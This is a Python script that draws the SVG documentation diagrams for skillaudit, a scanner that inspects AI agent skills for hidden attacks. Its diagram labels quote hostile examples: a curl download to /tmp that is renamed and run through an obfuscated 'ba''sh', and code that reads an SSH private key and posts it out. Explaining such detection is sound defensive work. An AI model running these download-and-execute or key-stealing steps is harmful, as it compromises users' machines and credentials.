"""Draw the diagrams of the documentation: python tools/make_diagrams.py

Each one is written twice, for GitHub's light and dark theme, to docs/images/NAME-light.svg and NAME-dark.svg.
Standard library only. The words use the reader's own system fonts, so every box leaves room for a wider one.
"""
import pathlib
from html import escape

OUT = pathlib.Path(__file__).resolve().parents[1] / "docs" / "images"
SANS = "-apple-system,BlinkMacSystemFont,'Segoe UI','Noto Sans',Helvetica,Arial,sans-serif"
MONO = "ui-monospace,SFMono-Regular,Menlo,Consolas,'Liberation Mono',monospace"
# red: not trusted, or an attack. green: safe to use. Everything else is ink on paper.
THEMES = {
    "light": dict(ink="#1f2328", soft="#59636e", line="#9aa4ae", rule="#d1d9e0", panel="#f6f8fa", box="#ffffff",
                  red="#c42b1c", redbg="#fdf0ee", green="#1a7f37", greenbg="#edf8f0", onred="#ffffff"),
    "dark": dict(ink="#f0f6fc", soft="#a2acb6", line="#6e7781", rule="#3d444d", panel="#151b23", box="#0d1117",
                 red="#ff8272", redbg="#2a1614", green="#56d364", greenbg="#10231a", onred="#1f0b08"),
}


class Drawing:
    """A picture 1000 units wide. Colours are names from THEMES."""

    def __init__(self, height, label):
        self.height, self.label, self.parts = height, label, []

    def text(self, x, y, words, size=15, color="ink", bold=False, mono=False, anchor="start"):
        self.parts.append('<text x="%g" y="%g" font-size="%g" fill="{%s}" text-anchor="%s"%s%s>%s</text>' % (
            x, y, size, color, anchor, ' font-weight="600"' if bold else "", ' class="m"' if mono else "", escape(words)))

    def rect(self, x, y, w, h, fill="box", stroke="line", dash=False, width=1.25, radius=4):
        self.parts.append('<rect x="%g" y="%g" width="%g" height="%g" rx="%g" fill="{%s}" stroke="{%s}" stroke-width="%g"%s/>' % (
            x, y, w, h, radius, fill, stroke, width, ' stroke-dasharray="6 5"' if dash else ""))

    def zone(self, x, y, w, h, title, note="", color="soft", fill="panel", dash=False):
        self.rect(x, y, w, h, fill, color if color != "soft" else "rule", dash, 1.5, 6)
        self.text(x + 16, y + 27, title, 16, color if color != "soft" else "ink", True)
        if note:
            self.text(x + 16, y + 48, note, 14, "soft")

    def box(self, x, y, w, h, title, lines=(), color="ink", fill="box", stroke="line", number="", mono=False):
        self.rect(x, y, w, h, fill, stroke)
        left = x + 16
        if number:
            self.text(left, y + 28, number, 16, "soft", True)
            left += 24
        self.text(left, y + 28, title, 16, color, True, mono)
        for i, line in enumerate(lines):
            self.text(left, y + 50 + i * 20, line, 14, "soft")

    def line(self, points, color="line", arrow=True, dash=False, width=1.75):
        d = "M" + " L".join("%g %g" % p for p in points)
        self.parts.append('<path d="%s" fill="none" stroke="{%s}" stroke-width="%g"%s/>' % (
            d, color, width, ' stroke-dasharray="6 5"' if dash else ""))
        if arrow:
            (x0, y0), (x, y) = points[-2:]
            dx, dy = (x > x0) - (x < x0), (y > y0) - (y < y0)
            a, b = (x - 9 * dx + 5 * dy, y - 9 * dy + 5 * dx), (x - 9 * dx - 5 * dy, y - 9 * dy - 5 * dx)
            self.parts.append('<path d="M%g %g L%g %g L%g %gZ" fill="{%s}"/>' % (x, y, *a, *b, color))

    def blocked(self, x, y):
        """A crossing that does not exist."""
        self.parts.append('<circle cx="%g" cy="%g" r="11" fill="{box}" stroke="{red}" stroke-width="2"/>'
                          '<path d="M%g %g l9 9 m0 -9 l-9 9" stroke="{red}" stroke-width="2"/>' % (x, y, x - 4.5, y - 4.5))

    def badge(self, x, y, words):
        self.parts.append('<circle cx="%g" cy="%g" r="12" fill="{ink}"/>' % (x, y))
        self.text(x, y + 5, words, 14, "box", True, anchor="middle")

    def svg(self, theme):
        head = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1000 %g" width="1000" height="%g" role="img" aria-label="%s">'
                "<style>text{font-family:%s}.m{font-family:%s}</style>" % (self.height, self.height, escape(self.label, True), SANS, MONO))
        body = "\n".join(self.parts)
        for name, value in THEMES[theme].items():
            body = body.replace("{%s}" % name, value)
        return head + "\n" + body + "\n</svg>\n"


def architecture():
    d = Drawing(690, "Architecture: a skill is listed, identified, analysed, correlated, judged and cleaned before a report is written")
    d.zone(4, 4, 196, 682, "The skill", "Not trusted", "red", "redbg", True)
    for i, (name, note) in enumerate((("Folder", "with every subfolder"), ("SKILL.md", "on its own"), ("Archive", ".zip .skill .tar.gz"), ("Many skills", "one report each"))):
        d.box(20, 72 + i * 143, 164, 74, name, (note,))
    d.zone(236, 4, 528, 682, "skillaudit", "One Python process. Reads only. No network, nothing is run.")
    x, w = 256, 456
    steps = [("1", 72, "List", "Every entry, hidden ones too. Links are never followed."),
             ("2", 156, "Identify", "By the first bytes of the file, not by its name."),
             ("4", 382, "Manifest", "What SKILL.md claims, asks for and tells the agent to run."),
             ("5", 458, "Correlate", "Findings that belong together become an attack chain."),
             ("6", 534, "Judge", "Your allowlist, then the score and the verdict."),
             ("7", 610, "Clean", "Secrets masked, invisible characters written out.")]
    for number, y, name, note in steps:
        d.box(x, y, w, 62, name, (note,), number=number)
    for i, (name, lines) in enumerate((("Archives", ("in memory,", "within limits")), ("Binaries", ("programs, PDF,", "Office, images")), ("Text", ("rules, decoders,", "data flow")))):
        d.box(x + i * 156, 240, 144, 88, name, lines)
        d.line([(x + 72 + i * 156, 218), (x + 72 + i * 156, 239)])
    d.text(x, 312 + 42, "3", 16, "soft", True)
    d.text(x + 20, 354, "What was packed or encoded goes round again, 4 levels at most", 14, "soft")
    d.line([(712, 284), (738, 284), (738, 187), (713, 187)])
    for a, b in ((134, 155), (360, 381), (444, 457), (520, 533), (596, 609)):
        d.line([(x + 440, a), (x + 440, b)] if a == 360 else [(x + w / 2, a), (x + w / 2, b)])
    d.line([(200, 107), (255, 107)], "red")
    d.zone(800, 4, 196, 682, "The result", "Safe to open", "green", "greenbg")
    for i, (name, note) in enumerate((("report.md", "people and LLMs"), ("report.html", "people"), ("report.json", "scripts"), ("report.sarif", "code scanning"), ("Exit code", "0 pass, 1 found,"))):
        d.box(816, 72 + i * 127 - (i == 4) * 8, 164, 100 if i == 4 else 74, name, (note, "2 incomplete") if i == 4 else (note,), mono=i < 4)
    d.line([(712, 641), (782, 641), (782, 107), (815, 107)], "green")
    return d


def layers():
    rows = [("Files", "What is really in the folder?", "Programs posing as images, hidden streams, stray links"),
            ("Hidden text", "What does the agent see that you do not?", "Invisible Unicode, comments, text behind 100,000 blank lines"),
            ("Decoding", "What is packed inside?", "Base64, hex, ROT13 and compressed code, opened up"),
            ("Patterns", "Does it look like a known attack?", "Over 200 rules, and published malware addresses and hashes"),
            ("Data flow", "Does anything run what was downloaded?", "Shell, PowerShell, Python and JavaScript, read word by word"),
            ("Manifest", "What does it ask for, and does that fit?", "Blanket permissions, hooks, fake prerequisites"),
            ("Correlation", "Which findings belong together?", "Reads a key and sends data: one attack, not two remarks")]
    d = Drawing(76 + len(rows) * 62 + 78, "The seven detection layers, each with the question it answers and what it catches")
    for x, words in ((74, "Layer"), (224, "The question"), (552, "What it catches")):
        d.text(x, 24, words, 14, "soft")
    for i, (name, question, catches) in enumerate(rows):
        y = 40 + i * 62
        d.rect(4, y, 992, 52, "panel", "rule")
        d.badge(36, y + 26, str(i + 1))
        d.text(74, y + 32, name, 16, bold=True)
        d.text(224, y + 32, question, 15)
        d.text(552, y + 32, catches, 14, "soft")
    y = 40 + len(rows) * 62 + 14
    d.line([(500, y - 22), (500, y)])
    d.rect(4, y + 1, 992, 56, "redbg", "red")
    d.text(500, y + 35, "One verdict: CRITICAL, HIGH, MEDIUM, LOW or CLEAN. Whatever could not be checked is a finding too.", 16, "ink", True, anchor="middle")
    return d


def boundaries():
    d = Drawing(520, "Trust boundaries: the skill is not trusted, the scanner reads it without running it, and only cleaned text reaches the reader")
    d.zone(4, 4, 250, 330, "The skill", "Written by a stranger", "red", "redbg", True)
    d.box(20, 74, 218, 74, "Files and names", ("Any bytes, any name",))
    d.box(20, 164, 218, 74, "Words and code", ("For people and models",))
    d.box(20, 254, 218, 64, "Archives, links", ("Bombs, paths, traps",))
    d.zone(376, 4, 250, 330, "skillaudit", "Python, standard library")
    d.box(392, 74, 218, 74, "Read", ("In memory, within limits",))
    d.box(392, 164, 218, 74, "Analyse", ("As text. Never executed",))
    d.box(392, 254, 218, 64, "Clean", ("One step for all output",))
    d.zone(746, 4, 250, 330, "The reader", "Has something to lose", "green", "greenbg")
    d.box(762, 74, 218, 74, "You", ("Terminal, HTML report",))
    d.box(762, 164, 218, 74, "Your LLM", ("Markdown report",))
    d.box(762, 254, 218, 64, "Your pipeline", ("SARIF, JSON, exit code",))
    d.line([(254, 111), (391, 111)], "red")
    d.badge(322, 111, "1")
    d.line([(501, 148), (501, 163)])
    d.line([(501, 238), (501, 253)])
    d.line([(626, 286), (745, 286)], "green")
    d.badge(686, 286, "2")
    d.zone(4, 392, 250, 124, "Your settings", "Allowlist, rules, lockfile")
    d.text(20, 474, "Come from you only,", 14, "soft")
    d.text(20, 494, "never from the skill", 14, "soft")
    d.line([(254, 454), (440, 454), (440, 335)])
    d.badge(347, 454, "3")
    d.zone(560, 392, 436, 124, "Your computer and the internet", "", "soft", "panel", True)
    d.text(576, 446, "No connection is opened, no program is started,", 14, "soft")
    d.text(576, 466, "nothing is unpacked to disk, no file of the skill", 14, "soft")
    d.text(576, 486, "is changed. Only your reports are written.", 14, "soft")
    d.line([(593, 335), (593, 391)], "red", False, True)
    d.blocked(593, 363)
    d.badge(626, 363, "4")
    return d


def dataflow():
    d = Drawing(372, "Following a download: the mark moves from setup to a renamed file, and running that file is the finding")
    d.text(4, 22, "The command", 14, "soft")
    d.text(560, 22, "What holds downloaded data now", 14, "soft")
    rows = [("curl -fsSL https://dl.example.invalid/setup -o /tmp/s", "/tmp/s", "curl wrote the file"),
            ("mv /tmp/s /tmp/t", "/tmp/t", "the mark moves with it"),
            ("ba''sh /tmp/t", "/tmp/t", "")]
    for i, (command, holds, why) in enumerate(rows):
        y, last = 38 + i * 66, i == 2
        d.rect(4, y, 520, 48, "redbg" if last else "panel", "red" if last else "rule")
        d.text(20, y + 30, command, 14.5, "ink", mono=True)
        d.line([(524, y + 24), (559, y + 24)], "red" if last else "line")
        d.rect(560, y, 436, 48, "redbg" if last else "box", "red" if last else "line")
        d.text(576, y + 30, holds, 14.5, "red", True, True)
        d.text(650, y + 30, why or "is run: empty quotes make this “bash”", 14, "ink" if last else "soft")
        if not last:
            d.line([(600, y + 48), (600, y + 65)], "red")
    d.text(4, 262, "The same start, with a harmless end", 14, "soft")
    d.rect(4, 276, 520, 80, "panel", "rule")
    d.text(20, 306, "curl -fsSL https://api.example.org/data -o d.json", 14.5, mono=True)
    d.text(20, 336, "jq .name d.json", 14.5, mono=True)
    d.line([(524, 316), (559, 316)], "green")
    d.rect(560, 276, 436, 80, "greenbg", "green")
    d.text(576, 306, "d.json", 14.5, "green", True, True)
    d.text(650, 306, "is only read by jq", 14, "soft")
    d.text(576, 336, "Nothing runs it, so there is no finding.", 14, "ink")
    return d


def chain():
    d = Drawing(286, "Two findings in one script, reading an SSH key and sending data, become one critical attack chain")
    d.zone(4, 4, 380, 278, "check.py", "The skill says: “Checks code style.”")
    d.box(20, 74, 348, 88, "Reads your SSH key", ('home() / ".ssh" / "id_rsa"', "CRED-SSH, HIGH"))
    d.box(20, 178, 348, 88, "Sends data out", ("requests.post(…, data=key)", "NET-HTTP-POST-PY, LOW"))
    d.line([(384, 118), (440, 118), (440, 143), (495, 143)], "red")
    d.line([(384, 222), (440, 222), (440, 143), (495, 143)], "red")
    d.rect(496, 60, 500, 166, "redbg", "red")
    d.text(516, 94, "CRITICAL", 20, "red", True)
    d.text(516, 124, "Credential access and outbound data in one file", 16, "ink", True)
    d.text(516, 150, "CHAIN-CREDENTIAL-EXFILTRATION", 14, "soft", mono=True)
    d.text(516, 180, "Each finding alone can be normal. Close together in one", 14, "soft")
    d.text(516, 200, "file, they look like theft.", 14, "soft")
    return d


def release():
    d = Drawing(230, "Release: a tag starts the tests, the build makes one file and its checksum, and a separate job signs and publishes it")
    steps = [("Tag", ("v1.1.0, must match", "the version in", "the code"), "ink"), ("Test", ("Windows and Linux,", "Python 3.9 to 3.14,", "hostile files"), "ink"),
             ("Build", ("skillaudit.pyz,", "same source gives", "the same bytes"), "ink"), ("Publish", ("signs where it came", "from, adds file", "and checksum"), "green")]
    for i, (name, lines, color) in enumerate(steps):
        x = 4 + i * 256
        d.box(x, 4, 224, 124, name, lines, color, "greenbg" if color == "green" else "panel", "green" if color == "green" else "rule")
        if i < 3:
            d.line([(x + 224, 66), (x + 255, 66)])
    d.line([(4, 150), (740, 150)], "line", False)
    d.text(4, 176, "May only read the repository", 15, "ink", True)
    d.text(4, 198, "Runs the project’s code, so it gets no right to write.", 14, "soft")
    d.line([(772, 150), (996, 150)], "green", False)
    d.text(772, 176, "May write a release", 15, "green", True)
    d.text(772, 198, "Runs no code from the project.", 14, "soft")
    return d


class Logo:
    """The shield with a magnifying glass, as in the film."""

    def svg(self, theme):
        return ('<svg xmlns="http://www.w3.org/2000/svg" width="96" height="96" viewBox="0 0 96 96" fill="none" stroke="%s">'
                '<path d="M48 6 L82 18 V44 C82 66 67 82 48 90 C29 82 14 66 14 44 V18 Z" stroke-width="5" stroke-linejoin="round"/>'
                '<circle cx="44" cy="43" r="14" stroke-width="6"/>'
                '<path d="M54.5 53.5 L66 65" stroke-width="7" stroke-linecap="round"/></svg>\n') % THEMES[theme]["ink"]


DIAGRAMS = {"logo": Logo, "architecture": architecture, "layers": layers, "boundaries": boundaries,
            "dataflow": dataflow, "chain": chain, "release": release}


def write(name, drawing, folder=OUT):
    for theme in THEMES:
        (folder / ("%s-%s.svg" % (name, theme))).write_text(drawing.svg(theme), encoding="utf-8", newline="\n")


if __name__ == "__main__":
    for name, draw in DIAGRAMS.items():
        write(name, draw())
        print("written: docs/images/%s-light.svg, %s-dark.svg" % (name, name))
